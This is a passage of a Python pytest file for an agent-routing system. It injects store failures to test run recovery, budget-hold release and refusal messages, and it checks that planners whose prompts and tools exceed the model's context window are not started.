        return finish(self, *arguments, **options)

    def unread(self: SqliteLedger, run_id: str, name: str) -> Any:
        if restarting[0] and (
            (failing == "the-header-once" and name == HANDOVER and not failed)
            or (
                failing == "the-receipt-every-try"
                and name == HANDOVER_PATCH
                and len(failed) < executing.TRIES
            )
        ):
            failed.append(name)
            raise UsageStoreError("database is locked")
        return read_note(self, run_id, name)

    salvaged, run = executing.Executor._salvaged, SqliteLedger.run
    ended: list[int] = []

    def kept(self: Executor, *arguments: Any, **options: Any) -> None:
        salvaged(self, *arguments, **options)
        ended.append(1)

    def unread_run(self: SqliteLedger, run_id: str) -> Any:
        if failing == "its-read-back-once" and ended and not failed:
            failed.append("run")
            raise UsageStoreError("database is locked")
        return run(self, run_id)

    monkeypatch.setattr(SqliteLedger, "finish", stopped)
    monkeypatch.setattr(SqliteLedger, "read_note", unread)
    monkeypatch.setattr(executing.Executor, "_salvaged", kept)
    monkeypatch.setattr(SqliteLedger, "run", unread_run)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    stopping[0], restarting[0] = False, True
    again = here.executor_again()
    again.salvage()
    assert failed
    if failing in ("the-receipt-every-try", "its-end-every-try"):
        assert here.served.status(submitted.run_id).state == "running"
        assert again.owes() == {submitted.run_id}
        again.settle(lambda _: True)
    assert again.owes() == frozenset()
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")
    assert result.status == "blocked" and result.patch is not None
    assert result.delivery is not None and result.delivery.state == "applied"
    _ended(here, submitted.run_id)


def test_a_hold_a_start_could_not_end_once_is_given_back_after_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A paid dispatch held and never launched by a supervisor that stopped, whose hold a
    next start cannot end once (a locked database), is not left uncertain by the start: the
    run is owed, and its hold is given back once the store lets it (``settle``)."""
    from agent_router.budget.store import UsageStoreError

    here = machine(tmp_path, registry=_metered, adapters={"claude-code": _HeldClaude})
    reserve = here.budgets.reserve

    def stopped(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        if agent_run.node == "implement":
            raise _Stopped
        return held

    here.budgets.reserve = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", budget="3.00"))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    settle = Recorded.settle
    failed: list[int] = []

    def once(self: Recorded, *arguments: Any, **options: Any) -> Any:
        if not failed:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return settle(self, *arguments, **options)

    monkeypatch.setattr(Recorded, "settle", once)
    again = here.executor_again()
    again.salvage()
    assert failed == [1] and again.owes() == {submitted.run_id}
    again.reconcile()
    again.settle(lambda _: True)
    assert again.owes() == frozenset()
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    [implement] = [one for one in result.agent_runs if one.node == "implement"]
    hold = here.budgets.account(submitted.run_id).hold(implement.agent_run_id)
    assert hold is not None and not hold.launched and hold.counted_usd == 0
    assert (implement.state, hold.state) == ("cancelled", "released")


@pytest.mark.parametrize("taken", ["taken", "not-yet-taken", "by-another-opening"])
def test_a_kept_start_whose_owner_could_not_be_told_is_carried_once_it_can(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, taken: str
) -> None:
    """A start the store kept and did not answer, whose read-back could not tell whether this
    opening of the store still holds it, is owed as a start, not as an end: once it can be
    told, the run is queued again and carried out once, not recovered as interrupted. Not
    taken by the supervisor yet, it stays owed. Another opening that took the store over
    has it: it is not queued here, and not owed."""
    from agent_router.budget.store import UsageStoreError

    start, holds = SqliteLedger.start, SqliteLedger.holds
    failing = [True]

    def unanswered(self: SqliteLedger, run_id: str, now: datetime) -> Any:
        state = start(self, run_id, now)
        if failing[0]:
            raise UsageStoreError("disk I/O error")
        return state

    def unknown(self: SqliteLedger) -> bool:
        if failing[0]:
            raise UsageStoreError("disk I/O error")
        return holds(self)

    monkeypatch.setattr(SqliteLedger, "start", unanswered)
    monkeypatch.setattr(SqliteLedger, "holds", unknown)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert here.served.status(submitted.run_id).state == "running"
    assert here.executor.owes() == {submitted.run_id}
    failing[0] = False
    if taken == "by-another-opening":
        _taken_over(here.ledger)
    queued: list[str] = []
    here.executor.settle(lambda run_id: queued.append(run_id) is None and taken == "taken")
    assert here.ledger.run(submitted.run_id).state is RunState.RUNNING
    if taken == "by-another-opening":
        assert queued == [] and here.executor.owes() == frozenset()
        return
    assert queued == [submitted.run_id]
    if taken == "not-yet-taken":
        assert here.executor.owes() == {submitted.run_id}
        return
    assert here.executor.owes() == frozenset()
    here.run(submitted.run_id)  # the supervisor's worker
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")


def _refused_at_its_end(monkeypatch: pytest.MonkeyPatch) -> list[int]:
    """The planner's answer is noted as turned down just before the run's end, which takes it:
    the ledger refuses that end. Returns the list of the ends offered to the ledger."""
    from agent_router.ledger.store import REJECTED_NOTE

    offer, finish = executing.Executor._offer, SqliteLedger.finish
    offers: list[int] = []

    def counted(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        offers.append(1)
        return finish(self, *arguments, **options)

    def noted(self: Executor, run_id: str, identity: Any, **options: Any) -> None:
        if not options.get("salvaging"):
            held = self._ledger.run(run_id)
            planner = next(one for one in held.agent_runs.values() if one.node == "plan")
            wrong = RejectedAnswer(
                agent_run_id=planner.agent_run_id,
                role=Role.PLANNER,
                model=planner.model.registry_id,
                reason="not_a_plan",
                nodes=0,
                at_fault=0,
            )
            name = f"{REJECTED_NOTE}{planner.agent_run_id}"
            self._ledger.turned_down(run_id, name, wrong.model_dump_json(), NOW, "planning", "no")
        offer(self, run_id, identity, **options)

    monkeypatch.setattr(executing.Executor, "_offer", noted)
    monkeypatch.setattr(SqliteLedger, "finish", counted)
    return offers


def _refusal_said(result: TaskResult, here: Machine) -> None:
    """The run failed with where its work is, bounded, and the whole of what the ledger said."""
    assert result.status == "failed" and result.error is not None and result.patch is None
    message = result.error.message
    assert message.startswith("the ledger refused the run's result; its work is the commit ")
    assert "in the run's repository <state>/runs/" in message
    assert "; the patch is <state>/runs/" in message
    assert "; the ledger said: the result takes an answer the run noted as turned down (" in message
    assert message.endswith(")") and len(message) <= 500
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")


@pytest.mark.parametrize(
    "ended", ["while-it-serves", "while-it-serves-unnoted", "at-a-start", "its-patch-read-once"]
)
def test_a_refused_result_is_never_offered_again_however_its_run_is_ended(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, ended: str
) -> None:
    """A delivered run whose result the ledger refused, and whose recovery the store did not
    keep at once, is not offered again through its hand-over, by a later try nor by a later
    start: the refusal is kept beside the run (``HANDOVER_REFUSED``), and remembered when
    the store does not keep it. It fails saying where its work is, each path from the
    router's state directory, deep as that is, and the whole reason; a read of the patch's
    record that fails once is made again, not left out."""
    from agent_router.budget.store import UsageStoreError
    from agent_router.ledger.executor import HANDOVER_PATCH, HANDOVER_REFUSED

    if ended == "while-it-serves-unnoted":
        note = SqliteLedger.note

        def unnoted(self: SqliteLedger, run_id: str, name: str, body: str) -> None:
            if name == HANDOVER_REFUSED:
                raise UsageStoreError("database is locked")
            note(self, run_id, name, body)

        monkeypatch.setattr(SqliteLedger, "note", unnoted)

    offers = _refused_at_its_end(monkeypatch)
    recover, read_note, refusal = (
        SqliteLedger.recover_run,
        SqliteLedger.read_note,
        executing.Executor._refusal,
    )
    failed: list[str] = []
    saying: list[int] = []

    def unkept(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        if ended != "its-patch-read-once" and not failed:
            failed.append("recovery")
            raise UsageStoreError("database is locked")
        return recover(self, *arguments, **options)

    def said(self: Executor, *arguments: Any) -> Any:
        saying.append(1)
        return refusal(self, *arguments)

    def once(self: SqliteLedger, run_id: str, name: str) -> Any:
        if ended == "its-patch-read-once" and saying and name == HANDOVER_PATCH and not failed:
            failed.append(name)
            raise UsageStoreError("database is locked")
        return read_note(self, run_id, name)

    monkeypatch.setattr(SqliteLedger, "recover_run", unkept)
    monkeypatch.setattr(SqliteLedger, "read_note", once)
    monkeypatch.setattr(executing.Executor, "_refusal", said)
    deep = tmp_path / "a-directory-of-the-person" / "with-another-in-it" / "and-a-third-one-too"
    deep.mkdir(parents=True)
    here = machine(deep, plan=README_PLAN)
    submitted = here.served.submit(here.request("Fix the typo in the docs."))
    here.run(submitted.run_id)
    assert failed
    if ended.startswith("while-it-serves"):
        assert here.executor.owes() == {submitted.run_id}
        here.executor.settle(lambda _: True)
    elif ended == "at-a-start":
        assert here.served.status(submitted.run_id).state == "running"
        _restart(here)
    assert offers == [1]
    _refusal_said(here.served.result(submitted.run_id), here)
    # A path outside the state directory is said by its end; a long reason keeps the room.
    outside = here.executor._bounded("/elsewhere/" + "x" * 300 + "/run")
    assert len(outside) == executing.PATH_CHARS and outside.endswith("x/run")
    long = here.executor._refusal(submitted.run_id, "y" * 1000)
    where, _, said = long.message.rpartition("; the ledger said: ")
    assert len(long.message) == 500 and "; the patch is <state>/runs/" in where
    assert said == "y" * len(said)


def test_a_malformed_record_of_the_patch_ends_the_run_with_what_else_was_recorded(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A record of the hand-over's patch that does not read as one (a list, not an object) is
    no record, not a store that failed: the next start ends the run blocked with the commit
    and says the record could not be read; nothing is owed."""
    from agent_router.ledger.executor import HANDOVER_PATCH

    note = SqliteLedger.note

    def stopped(self: Any, run_id: str, name: str, body: str) -> None:
        if name == HANDOVER_PATCH:
            note(self, run_id, name, json.dumps([body]))
            raise _Stopped
        note(self, run_id, name, body)

    monkeypatch.setattr(SqliteLedger, "note", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.setattr(SqliteLedger, "note", note)
    again = here.executor_again()
    again.salvage()
    assert again.owes() == frozenset()
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None
    messages = [one.message for one in result.blockers]
    assert any("its work is the commit" in one for one in messages)
    assert any(
        one.startswith("the record of the hand-over's patch does not read") for one in messages
    )


@pytest.mark.parametrize("read", ["once", "every-try"])
def test_a_hand_over_is_offered_once_in_a_pass_whatever_reads_fail_after_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, read: str
) -> None:
    """A hand-over whose end was kept is not offered again for a read of the run that fails
    after it: read again, or the run is owed and read at the next settlement."""
    from agent_router.budget.store import UsageStoreError

    finish, run = SqliteLedger.finish, SqliteLedger.run
    offered: list[int] = []
    failed: list[int] = []

    def counted(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        offered.append(1)
        if len(offered) <= executing.TRIES:
            raise UsageStoreError("database is locked")
        return finish(self, *arguments, **options)

    def unread(self: SqliteLedger, run_id: str) -> Any:
        held = run(self, run_id)
        limit = 1 if read == "once" else executing.TRIES
        if len(offered) > executing.TRIES and held.state in TERMINAL_STATES and len(failed) < limit:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return held

    monkeypatch.setattr(SqliteLedger, "finish", counted)
    monkeypatch.setattr(SqliteLedger, "run", unread)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    # Its own end ``TRIES`` times, then its hand-over's once: kept.
    assert len(offered) == executing.TRIES + 1
    if read == "every-try":
        assert here.executor.owes() == {submitted.run_id}
        here.executor.settle(lambda _: True)
        assert len(offered) == executing.TRIES + 1
    assert here.executor.owes() == frozenset()
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.delivery is not None


def test_an_end_kept_whose_answer_was_lost_is_offered_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run's end the store kept and did not answer is read back as kept: the run is not
    offered again, and ends as it was kept."""
    from agent_router.budget.store import UsageStoreError

    finish = SqliteLedger.finish
    offered: list[int] = []

    def lost(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        offered.append(1)
        held = finish(self, *arguments, **options)
        if len(offered) == 1:
            raise UsageStoreError("disk I/O error")
        return held

    monkeypatch.setattr(SqliteLedger, "finish", lost)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert offered == [1] and here.executor.owes() == frozenset()
    assert here.served.result(submitted.run_id).status == "completed"
    _ended(here, submitted.run_id)


def test_a_failed_run_whose_hand_over_is_not_kept_is_owed_after_its_offers(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run the router fails in after its delivery, whose hand-over's end the store does not
    keep, is owed after ``TRIES`` offers of it, not offered again by each try of its cleanup;
    it ends by its hand-over once the store lets it (``settle``)."""
    from agent_router.budget.store import UsageStoreError

    finish = SqliteLedger.finish
    offered: list[int] = []

    def broken(*_: Any, **__: Any) -> None:
        raise OSError(5, "Input/output error")

    def locked(self: SqliteLedger, *arguments: Any, **options: Any) -> Any:
        offered.append(1)
        raise UsageStoreError("database is locked")

    monkeypatch.setattr(Executor, "_end", broken)
    monkeypatch.setattr(SqliteLedger, "finish", locked)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert len(offered) == executing.TRIES
    assert here.executor.owes() == {submitted.run_id}
    monkeypatch.setattr(SqliteLedger, "finish", finish)
    here.executor.settle(lambda _: True)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.delivery is not None
    assert result.delivery.state == "applied"


#: A large tool surface of the person's gateway, as a monitoring server's can be: 400 tools the
#: planner's profile may read, whose names a Claude Code child is handed (about 28 KB).
MANY = [
    {
        "capability": "monitoring-read",
        "server": "zabbix",
        "tools": [f"item_get_{number:04d}_of_a_host_by_its_name" for number in range(400)],
        "effect": "read",
    }
]


@pytest.mark.parametrize("rules", [None, MANY], ids=["few-tools", "many-tools"])
def test_a_planner_whose_window_cannot_hold_its_question_and_tools_is_never_started(
    tmp_path: Path, rules: list[dict[str, Any]] | None
) -> None:
    """A planner's client is handed the name of every tool of its profile with the question
    (ADR 0029). Sonnet's window leaves it 28,000 tokens to read: the question and a few tools
    fit, and it is asked with ``ToolSearch``; with 400 tools they do not, and it is passed over
    before anything is held for it or started."""

    def small(models: dict[str, Any]) -> None:
        for model in models["models"]:
            if model["id"] == "claude-sonnet":
                model["context_window"] = 60_000

    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(
            tmp_path,
            plan=_plan(_reader("look", "Say what docs/README.md says.")),
            person=url,
            rules=rules,
            registry=small,
        )
        submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    planners = [one for one in _clients_started(here) if "claude-sonnet-5-5" in one["arguments"]]
    planned = [one for one in result.agent_runs if one.node == "plan"]
    if rules is None:
        assert result.status == "completed", (result.blockers, result.error)
        (started,) = planners
        words = started["arguments"]
        assert "mcp__tools" in words and "ToolSearch" in words[words.index("--tools") + 1]
        assert [one.model.registry_id for one in planned] == ["claude-sonnet"]
        return
    # Nothing held, numbered or started for it: no other planner, so no plan.
    assert planners == [] and planned == []
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["no_eligible_model"]
    held = [
        line.event
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "dispatch_reserved"
    ]
    assert [one.dispatch.role for one in held] == [Role.CLASSIFIER]
    assert not person.calls


def _counted_by_the_executor(
    monkeypatch: pytest.MonkeyPatch, size: Callable[[str, Role], int]
) -> None:
    """What the executor counts for a dispatch's tools when it is asked or launched, as if the
    run's terms had changed since it was routed: routing and the choice of a planner count as
    the terms said then."""
    from agent_router.routing import route

    held = SimpleNamespace(**vars(route))
    held.tools_handed = lambda terms, entry, role: size(entry.id, role)
    monkeypatch.setattr(executing, "routing", held)


def test_a_planner_whose_question_and_tools_no_longer_fit_when_it_is_asked_is_passed_over(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Chosen when its tools were none, the planner is held again when it is asked, to the
    question and the tools its client would be handed now (ADR 0029): Sonnet is not asked and
    nothing is held for it, and the next planner is."""
    monkeypatch.setattr(planning, "tools_handed", lambda terms, entry, role: 0)
    _counted_by_the_executor(
        monkeypatch,
        lambda model, role: 10**6 if (model, role) == ("claude-sonnet", Role.PLANNER) else 0,
    )
    here = machine(
        tmp_path,
        plan=LOOKS,
        codex=_codex_answers_the_planner(LOOKS),
        registry=_codex_asked_too("planner"),
    )
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    planned = [one.model.registry_id for one in result.agent_runs if one.node == "plan"]
    assert planned == ["gpt-codex"]
    held = [
        (line.event.dispatch.role, line.event.dispatch.model)
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "dispatch_reserved"
    ]
    assert (Role.PLANNER, "claude-sonnet") not in held


def test_a_step_whose_prompt_and_tools_are_more_than_its_model_may_read_is_not_started(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A step's prompt is known once its dependencies ended. With what its client would be
    handed for the run's tools, it is held to what the model may read before it is started
    (ADR 0029)."""
    _counted_by_the_executor(
        monkeypatch, lambda model, role: 10**6 if role is Role.INVESTIGATOR else 0
    )
    here = machine(tmp_path, plan=_plan(_reader("look", "LOOK: what does docs/a.md say?")))
    submitted = here.served.submit(here.request("What does docs/a.md say?"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    looked = [one for one in result.agent_runs if one.node == "look"]
    assert looked and result.status != "completed", (
        result.status,
        result.blockers,
        [(one.node, one.state, one.error) for one in result.agent_runs],
    )
    for one in looked:
        assert one.state == "failed" and one.error is not None, one
        assert one.error.code == "policy_denied"
        assert "the step's prompt and its tools" in one.error.message
    started = [json.dumps(seen) for seen in _clients_started(here)]
    assert not any("LOOK:" in one for one in started)


#: A second planner's answer of readers alone, one asking for what nobody gave.
READS_INVENTED = {
    **LOOKS,
    "nodes": [{**LOOKS["nodes"][0], "capabilities": ["read-repo", "invented"]}],
}


@pytest.mark.parametrize(
    ("again", "nodes"), [(INVENTED, 4), (READS_INVENTED, 1)], ids=["writers", "readers-only"]
)
def test_a_second_planner_s_answer_that_is_not_taken_is_recorded_as_its_own(
    tmp_path: Path, again: dict[str, Any], nodes: int
) -> None:
    """Asked again after its readers reported (ADR 0025), a planner whose answer is turned down
    is recorded by the router's reason, as the dispatch of the second planner and not of the
    first (ADR 0029). Readers alone are turned down alike, and are no answer "unchanged"."""
    here = _pilot(tmp_path, again=again)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    (replanned,) = [one for one in result.agent_runs if one.node == "replan"]
    assert replanned.state == "succeeded"
    assert [(one.agent_run_id, one.reason, one.nodes, one.at_fault) for one in result.rejected] == [
        (replanned.agent_run_id, "capability_not_given", nodes, nodes)
    ]
    assert result.status != "completed" or result.plan != result.investigation
    turned = [
        line.event.agent_run_id
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "answer_rejected"
    ]
    assert turned == [replanned.agent_run_id]
    for word in words_of(again):
        assert word not in result.canonical_json(), word


def test_a_dispatch_s_broker_offers_only_what_its_size_counted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """While a dispatch runs, the operator gives back a tool its terms did not count and takes
    one away that they did: its broker offers neither (ADR 0029)."""
    terms = _terms_of_desks(monkeypatch)
    made = executing.Executor._tool_terms
    taken: list[str] = []

    def changed(self: Executor, run: Any, policy: Any) -> Any:
        now = made(self, run, policy)
        if not now.rules:
            return now
        rules = {name: rule for name, rule in now.rules.items() if name not in taken}
        rules["Atlassian__givenBack"] = next(iter(now.rules.values()))
        return replace(now, rules=rules)

    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        run = here.served.status(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    [held] = terms
    counted = set(held().rules)
    assert counted and "Atlassian__givenBack" not in counted
    taken.append(sorted(counted)[0])
    monkeypatch.setattr(executing.Executor, "_tool_terms", changed)
    assert set(held().rules) == counted - set(taken)
    assert run.run_id == submitted.run_id
